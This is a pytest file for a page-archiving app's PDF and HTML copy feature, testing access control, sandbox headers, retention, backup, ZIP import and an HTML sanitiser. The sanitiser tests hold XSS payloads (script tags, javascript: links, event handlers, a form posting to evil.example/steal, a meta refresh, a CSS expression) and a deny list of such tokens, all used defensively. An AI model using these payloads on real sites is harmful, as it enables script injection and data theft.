"""MARK-24 Archiv als PDF und HTML: every version the page browser makes also as a PDF and as one HTML file, both off
by the operator's ticks, too large or failed copies missing with their reason, none for a file, served only to who may
read the list (the HTML in a sandbox), going with the screenshot, in the space, the backup and the ZIP. The HTML file
itself (no script, nothing that loads, pictures and styles inside) is ``page_copy``'s, tested here without Chromium;
the real browser is in ``test_mark4_browser.py``."""

from __future__ import annotations

import base64
import io
import zipfile
from datetime import timedelta
from urllib.parse import quote

import pytest
from sqlalchemy import select

from app import clock
from app.config import get_settings
from app.db import SessionLocal
from app.models_archive import Version
from app.services import archive, backup_hooks, browser, check_keep, page_copy, scheduler, settings_service
from app.services.backup_hooks import ARCHIVE_NAME

from .conftest import make_account, new_client
from .test_mark4 import LONG, Engine, _html, _image, _list, _now, _save, _versions, make_site
from .test_mark15 import _entries, _read, _run
from .test_mark16 import _file, _made

PDF = b"%PDF-1.7 die Seite als PDF " + b"x" * 200
HTML = b"<!DOCTYPE html><html><head></head><body><p>Die Seite als HTML</p></body></html>"


class CopyEngine(Engine):
    """The stand-in browser with the copies a visit asks for, or their reasons."""

    def __init__(self, pdf_missing: str = "", html_missing: str = "", **extra) -> None:
        super().__init__(**extra)
        self.pdf_missing, self.html_missing = pdf_missing, html_missing

    def __call__(self, visit: browser.Visit) -> browser.Rendered:
        rendered = super().__call__(visit)
        if rendered.error:
            return rendered
        if "pdf" in visit.copies:
            rendered.pdf, rendered.pdf_missing = (None, self.pdf_missing) if self.pdf_missing else (PDF, "")
        if "html" in visit.copies:
            rendered.html, rendered.html_missing = (None, self.html_missing) if self.html_missing else (HTML, "")
        return rendered


@pytest.fixture
def site():
    return make_site()


@pytest.fixture
def engine() -> CopyEngine:
    made = CopyEngine()
    browser.ENGINE[0] = made
    return made


def _saved(client, site, url: str = "https://ferienhaus.example.com/") -> dict:
    site.add(url, _html())
    entry = _save(client, url, _list(client)["id"])
    scheduler.run_pending()
    return entry


def _settings(**values) -> None:
    with SessionLocal() as db:
        settings_service.save(db, values)


# --- Making them (AC-1, AC-5, EC-2, EC-3, EC-4, EC-7) ---------------------------------------------------------------


def test_ac1_ac3_a_version_from_the_browser_has_a_pdf_and_an_html_file_with_their_sizes(client, account, site, engine):
    """MARK-24 AC-1, AC-3: the first version asks the browser for both and keeps them beside text and screenshot; the
    versions name their sizes."""
    entry = _saved(client, site)
    assert engine.visits[-1].copies == ("pdf", "html")
    [version] = _versions(entry["id"])
    folder = archive.version_dir(version)
    assert (folder / archive.PDF_FILE).read_bytes() == PDF and (folder / archive.HTML_FILE).read_bytes() == HTML
    assert version.pdf_bytes == len(PDF) and version.html_bytes == len(HTML) and version.shot_bytes > 0
    shown = client.get(f"/api/entries/{entry['id']}/versions").json()["versions"][0]
    assert shown["pdf_bytes"] == len(PDF) and shown["html_bytes"] == len(HTML)
    assert shown["pdf_missing"] == "" and shown["html_missing"] == ""


def test_ac5_ec7_the_operators_ticks_stop_new_copies_and_old_ones_stay(client, account, site, engine):
    """MARK-24 AC-5, EC-7: off, new versions come without them; the ones made before keep theirs; nothing is made
    afterwards for older versions."""
    entry = _saved(client, site)
    values = client.get("/api/server/check-keep").json()["values"]
    assert values["page_pdf"] is True and values["page_html"] is True
    answer = client.put("/api/server/check-keep", json={"values": {**values, "page_pdf": False}, "confirm": False})
    assert answer.status_code == 200, answer.text
    assert _now(client, entry["id"]).status_code == 200
    clock.shift(timedelta(minutes=5))
    scheduler.run_pending()
    first, second = _versions(entry["id"])
    assert engine.visits[-1].copies == ("html",)
    assert first.pdf_bytes == len(PDF) and second.pdf_bytes == 0 and second.pdf_missing == ""
    assert second.html_bytes == len(HTML)
    _settings(page_pdf=False, page_html=False)
    assert _now(client, entry["id"]).status_code == 200
    clock.shift(timedelta(minutes=5))
    scheduler.run_pending()
    assert engine.visits[-1].copies == ()
    assert _versions(entry["id"])[0].pdf_bytes == len(PDF)


def test_ac5_an_old_client_without_the_ticks_leaves_them_on(client, account):
    """MARK-24 AC-5: a set of values from before MARK-24 (without the two ticks) keeps them on."""
    values = client.get("/api/server/check-keep").json()["values"]
    old = {key: value for key, value in values.items() if key not in ("page_pdf", "page_html")}
    assert client.put("/api/server/check-keep", json={"values": old, "confirm": False}).status_code == 200
    with SessionLocal() as db:
        assert check_keep.current(db).copies == ("pdf", "html")
    bad = client.put("/api/server/check-keep", json={"values": {**values, "page_pdf": "ja"}, "confirm": False})
    assert bad.status_code == 422


def test_ec2_ec3_a_too_large_or_failed_copy_is_missing_with_its_reason_the_version_comes(client, account, site):
    """MARK-24 EC-2, EC-3: the version comes with text and screenshot; the copy says why it is missing; the fetch
    counts as a success."""
    browser.ENGINE[0] = CopyEngine(pdf_missing="too_large", html_missing="failed")
    entry = _saved(client, site)
    [version] = _versions(entry["id"])
    assert version.shot_bytes > 0 and "Ferienhaus" in version.text
    assert (version.pdf_bytes, version.pdf_missing, version.html_bytes, version.html_missing) == (
        0, "too_large", 0, "failed")
    assert not (archive.version_dir(version) / archive.PDF_FILE).exists()
    detail = client.get(f"/api/entries/{entry['id']}").json()
    assert detail["archive_state"] == "ok" and detail["archive_error"] in ("", None)


def test_ec4_a_file_or_a_page_without_the_browser_gets_no_copies(client, account, site, engine):
    """MARK-24 EC-4: a PDF address keeps its file only; without the browser there is only text."""
    site.add("https://docs.example.com/plan.pdf", b"%PDF-1.4 ein Plan", kind="application/pdf")
    pdf_entry = _save(client, "https://docs.example.com/plan.pdf", _list(client, "Pläne")["id"])
    scheduler.run_pending()
    [version] = _versions(pdf_entry["id"])
    assert version.kind == "pdf" and version.pdf_bytes == 0 and version.html_bytes == 0
    assert not (archive.version_dir(version) / archive.PDF_FILE).exists()
    browser.ENGINE[0] = CopyEngine(error="browser_missing")
    entry = _saved(client, site, "https://simpel.example.com/")
    [plain] = _versions(entry["id"])
    assert plain.shot_bytes == 0 and plain.pdf_bytes == 0 and plain.pdf_missing == "" and plain.html_missing == ""


def test_ac1_a_watchers_version_from_a_fetch_without_copies_gets_them(client, account, site, engine):
    """MARK-24 AC-1: a page fetched without the copies (a watcher's check) is opened again for them when a version
    comes of it."""
    entry = _saved(client, site)
    with SessionLocal() as db:
        job = scheduler.Job(entry_id=entry["id"], url="https://ferienhaus.example.com/", host="ferienhaus.example.com",
                            allow_home=False, now=clock.now())
        from app.services import fetcher

        job.page = fetcher.Page("ok", status=200, final_url="https://ferienhaus.example.com/", text=LONG,
                                shot=_image("JPEG"), shot_size=(64, 48))
        job.versions = [(archive.CHANGE, None, None)]
        db.commit()
    before = len(engine.visits)
    scheduler._version(job, True, ("pdf", "html"))
    assert len(engine.visits) == before + 1 and engine.visits[-1].copies == ("pdf", "html")
    newest = _versions(entry["id"])[-1]
    assert newest.pdf_bytes == len(PDF) and newest.html_bytes == len(HTML)


# --- Serving them (AC-3, AC-4, EC-6) --------------------------------------------------------------------------------


def test_ac3_ac4_opening_and_downloading_with_the_sandbox(client, account, site, engine):
    """MARK-24 AC-3, AC-4: the PDF opens inline, the HTML in a sandbox that runs nothing and loads nothing from
    outside; "Herunterladen" names the file after title and date."""
    entry = _saved(client, site)
    [version] = _versions(entry["id"])
    base = f"/api/entries/{entry['id']}/versions/{version.id}"
    pdf = client.get(f"{base}/pdf")
    assert pdf.status_code == 200 and pdf.content == PDF and pdf.headers["content-type"] == "application/pdf"
    assert pdf.headers["content-disposition"].startswith("inline")
    page = client.get(f"{base}/html")
    assert page.status_code == 200 and page.content == HTML and page.headers["content-type"].startswith("text/html")
    policy = page.headers["content-security-policy"]
    assert policy.startswith("sandbox;") and "default-src 'none'" in policy and "script" not in policy
    assert page.headers["x-content-type-options"] == "nosniff"
    day = version.created_at.strftime("%Y-%m-%d")
    down = client.get(f"{base}/pdf?download=1")
    assert down.headers["content-disposition"].startswith("attachment")
    assert quote(f"Ferienhaus am See {day}.pdf") in down.headers["content-disposition"]
    html_down = client.get(f"{base}/html?download=1")
    assert html_down.headers["content-type"] == "application/octet-stream"
    assert quote(f"Ferienhaus am See {day}.html") in html_down.headers["content-disposition"]


def test_ec6_nobody_without_the_list_and_no_guest_gets_them(client, account, site, engine):
    """MARK-24 EC-6: another account and somebody not signed in get nothing; a version without a copy answers 404."""
    entry = _saved(client, site)
    [version] = _versions(entry["id"])
    base = f"/api/entries/{entry['id']}/versions/{version.id}"
    with new_client(make_account("cleo")) as cleo:
        for kind in ("pdf", "html"):
            assert cleo.get(f"{base}/{kind}").status_code in (403, 404)
    with new_client() as nobody:
        for kind in ("pdf", "html"):
            assert nobody.get(f"{base}/{kind}").status_code == 401
    with SessionLocal() as db:
        db.get(Version, version.id).html_bytes = 0
        db.commit()
    assert client.get(f"{base}/html").status_code == 404


# --- Keeping, space, backup, ZIP (AC-6, AC-7, AC-8) -----------------------------------------------------------------


def test_ac6_they_go_with_the_screenshot_and_count_in_the_question(client, account, site, engine):
    """MARK-24 AC-6: past the server's age for screenshots both go too; the question before lower limits counts them;
    a version that goes takes them along."""
    entry = _saved(client, site)
    for _ in range(2):
        assert _now(client, entry["id"]).status_code == 200
        clock.shift(timedelta(minutes=5))
        scheduler.run_pending()
    with SessionLocal() as db:
        for version in db.scalars(select(Version).where(Version.entry_id == entry["id"])):
            version.created_at = clock.now() - timedelta(days=40)
        db.commit()
        old = check_keep.current(db)
        new = check_keep.CheckKeep(**{**old.values(), "keep_shots": "30d"})
        count, size = archive.retention_impact(db, old, new)
    versions = _versions(entry["id"])
    assert count == 2 and size == sum(version.shot_bytes + len(PDF) + len(HTML) for version in versions[1:])
    with SessionLocal() as db:
        settings_service.save(db, {"keep_shots": "30d"})
        archive.apply_ages(db)
    after = _versions(entry["id"])
    assert [version.shot_dropped for version in after] == [False, True, True]
    gone = after[1]
    assert gone.pdf_bytes == 0 and gone.html_bytes == 0
    assert not (archive.version_dir(gone) / archive.PDF_FILE).exists()
    assert not (archive.version_dir(gone) / archive.HTML_FILE).exists()
    assert (archive.version_dir(after[0]) / archive.PDF_FILE).exists()
    shown = client.get(f"/api/entries/{entry['id']}/versions").json()["versions"]
    assert [row["pdf_bytes"] for row in shown] == [0, 0, len(PDF)]
    with SessionLocal() as db:
        folder = archive.version_dir(after[2])
        archive._drop(db, db.get(Version, after[2].id))
        db.commit()
    assert not folder.exists()


def test_ac7_they_count_in_the_space_and_are_in_the_backup(client, account, site, engine):
    """MARK-24 AC-7: the space of the page archive holds them; the backup packs them under its rules."""
    entry = _saved(client, site)
    [version] = _versions(entry["id"])
    space = check_keep.space()
    assert space.archives >= len(PDF) + len(HTML)
    names = {name for name, _path in backup_hooks.archive_files(get_settings().archive_dir)}
    for file in (archive.PDF_FILE, archive.HTML_FILE):
        name = f"{entry['id']}/{version.folder}/{file}"
        assert name in names and ARCHIVE_NAME.fullmatch(name)


def test_ac8_the_zip_holds_them_and_the_import_makes_them_again(client, account, site, engine):
    """MARK-24 AC-8: the ZIP with copies has page.pdf and page.html of each version; the import writes them again."""
    entry = _saved(client, site)
    data = _file(client, _made(client, format="zip", shots=True, copies=True))
    names = zipfile.ZipFile(io.BytesIO(data)).namelist()
    assert any(name.endswith("/page.pdf") for name in names) and any(name.endswith("/page.html") for name in names)
    without = _file(client, _made(client, format="zip", shots=True, copies=False))
    assert not any(name.endswith("/page.pdf") for name in zipfile.ZipFile(io.BytesIO(without)).namelist())
    other = make_account("ben")
    with new_client(other) as ben:
        job = _read(ben, "nexmark", data, "nexmark.zip")
        done = _run(ben, job, skip_known=True, watchers="none")
        assert done["state"] == "done" and done["result"]["entries"] == 1
        [made] = _entries(other.id)
        [version] = _versions(made.id)
        assert (archive.version_dir(version) / archive.PDF_FILE).read_bytes() == PDF
        # MARK-27 (B472): the HTML copy of a ZIP is cleaned again on the way in.
        copied = (archive.version_dir(version) / archive.HTML_FILE).read_bytes()
        assert b"Die Seite als HTML" in copied and version.html_bytes == len(copied)
        assert version.pdf_bytes == len(PDF)
    assert entry["id"] != made.id


# --- The HTML file itself (AC-2, AC-4, EC-1, EC-5) ------------------------------------------------------------------

PNG = _image("PNG", (4, 4))
FONT = b"wOF2-font-bytes"


def _resources() -> page_copy.Resources:
    found = page_copy.Resources()
    found.add("https://site.example/bild.png", "image/png", PNG)
    found.add("https://site.example/font.woff2", "font/woff2", FONT)
    found.add("https://site.example/a.css", "text/css",
              b"@import url('b.css') print; body { background: url(bild.png) } @font-face { src: url(font.woff2) }")
    found.add("https://site.example/b.css", "text/css", b"p { color: red }")
    found.add("https://site.example/evil.html", "text/html", b"<script>alert(1)</script>")
    return found


def _build(body: str, sheets: list | None = None, head: str = "") -> str:
    snapshot = {"html": f"<html lang='de'><head>{head}</head><body>{body}</body></html>",
                "sheets": sheets or [], "base": "https://site.example/seite/"}
    return page_copy.build(snapshot, _resources(), "Titel <x>").decode("utf-8")


def test_ac2_pictures_styles_and_fonts_are_inside_what_is_missing_does_not_load():
    """MARK-24 AC-2: pictures, style sheets (with @import) and fonts become ``data:``; an address the browser did not
    fetch loses its source instead of loading; links stay links."""
    made = _build("<img src='https://site.example/bild.png' alt='Bild'><img src='https://fremd.example/x.png' alt='Weg'>"
                  "<a href='/anderswo'>weiter</a><div style=\"background:url('/bild.png')\">x</div>",
                  sheets=[{"href": "https://site.example/a.css", "text": None, "base": "https://site.example/a.css",
                           "media": ""},
                          {"href": "", "text": "h1 { background: url(../bild.png) } i { background: url(nope.png) }",
                           "base": "https://site.example/seite/", "media": "screen"}])
    picture = "data:image/png;base64," + base64.b64encode(PNG).decode()
    assert f'<img src="{picture}" alt="Bild">' in made
    assert '<img alt="Weg">' in made
    assert '<a href="https://site.example/anderswo">weiter</a>' in made
    assert f"url(&quot;{picture}&quot;)" in made  # inside the style attribute
    assert "@media print {\np { color: red }" in made
    assert "data:font/woff2;base64," + base64.b64encode(FONT).decode() in made
    assert "@media screen {" in made and 'url("data:,")' in made
    assert "<title>Titel &lt;x&gt;</title>" in made and 'lang="de"' in made
    assert "http-equiv=\"Content-Security-Policy\" content=\"default-src 'none'" in made
    assert "fremd.example" not in made and "nope.png" not in made


def test_ac2_no_address_hides_in_image_set_or_behind_an_escape():
    """MARK-24 AC-2: ``image-set("https://…" 1x)`` and an escaped ``\\75 rl(https://…)`` name nothing outside the copy;
    a text with a colon in it stays."""
    made = _build("<div style='background:\\75 rl(https://fremd.example/a.png)'>x</div>",
                  sheets=[{"href": "", "text": 'i { background-image: image-set("https://fremd.example/b.png" 1x) }'
                                                ' b::before { content: "Hinweis: gut" }',
                           "base": "https://site.example/seite/", "media": ""}])
    assert "fremd.example" not in made
    assert '"Hinweis: gut"' in made


def test_ac8_a_copy_in_the_zip_larger_than_a_copy_made_here_is_left_out(client, account, site, engine, monkeypatch):
    """MARK-24 AC-8, EC-2: the import keeps the limit of a copy made here; the version comes without the copy."""
    _saved(client, site)
    data = _file(client, _made(client, format="zip", shots=True, copies=True))
    monkeypatch.setattr(browser, "COPY_MOST", len(PDF) - 1 if len(PDF) <= len(HTML) else len(HTML) - 1)
    other = make_account("ben")
    with new_client(other) as ben:
        done = _run(ben, _read(ben, "nexmark", data, "nexmark.zip"), skip_known=True, watchers="none")
        assert done["state"] == "done" and done["result"]["entries"] == 1
        [made] = _entries(other.id)
        [version] = _versions(made.id)
        assert not version.pdf_bytes or not version.html_bytes


def test_ec5_ec1_nothing_runs_and_nothing_loads():
    """MARK-24 EC-5, AC-4: scripts, ``on…`` attributes, ``javascript:`` links, forms, ``<meta http-equiv=refresh>``,
    frames, objects, SVG scripts and HTML behind ``data:`` are gone or harmless; ``</style>`` in a sheet cannot break
    out."""
    made = _build(
        "<script>alert(1)</script><p onclick='alert(2)' ONMOUSEOVER='x()'>Text</p>"
        "<a href='javascript:alert(3)'>böse</a><a href=' JavaScript:alert(4)'>auch</a>"
        "<form action='https://evil.example/steal' method='post'><input name='q' formaction='//evil.example'>"
        "<button type='submit'>los</button></form>"
        "<iframe src='https://evil.example'></iframe><object data='x.swf'></object><embed src='x'>"
        "<svg><script>alert(5)</script><a xlink:href='javascript:alert(6)'><text>s</text></a>"
        "<set attributeName='href' to='javascript:alert(7)'></set><use href='#ok'></use>"
        "<image href='https://site.example/evil.html'></image></svg>"
        "<img src='data:text/html,<script>alert(8)</script>'><img src='https://site.example/evil.html'>"
        "<video src='v.mp4' poster='p.png'></video><base href='https://evil.example/'>"
        "<div style='width: expression(alert(9)); background: url(javascript:alert(10))'>x</div>",
        sheets=[{"href": "", "text": "p::after { content: '</style><script>alert(11)</script>' }",
                 "base": "https://site.example/", "media": ""}],
        head="<meta http-equiv='refresh' content='0;url=https://evil.example'><link rel='prefetch' href='//evil'>",
    )
    lower = made.lower()
    assert "<script" not in lower.replace("<\\/style><script>alert(11)</script>", "")
    for bad in ("onclick", "onmouseover", "javascript:", "evil.example", "<iframe", "<object", "<embed", "<video",
                "<set", "<base", "refresh", "expression(", "data:text/html", "formaction", "action=", "<link"):
        assert bad not in lower, bad
    assert '<use href="#ok"></use>' in made
    assert '<button type="button">' in made
    assert "<\\/style>" in made


def test_ec2_resources_have_limits():
    """MARK-24 EC-2: one resource over its limit is not put inside, nor anything past the sum."""
    found = page_copy.Resources()
    found.add("https://a.example/big.png", "image/png", b"x" * (page_copy.RESOURCE_MOST + 1))
    assert found.data_url("https://a.example/big.png") is None
    found.add("https://a.example/ok.png", "image/png; charset=binary", b"png")
    assert found.data_url("https://a.example/ok.png#frag") == "data:image/png;base64," + base64.b64encode(b"png").decode()
    found.add("https://a.example/odd", "text/x<script>", b"y")
    assert found.data_url("https://a.example/odd").startswith("data:application/octet-stream;")
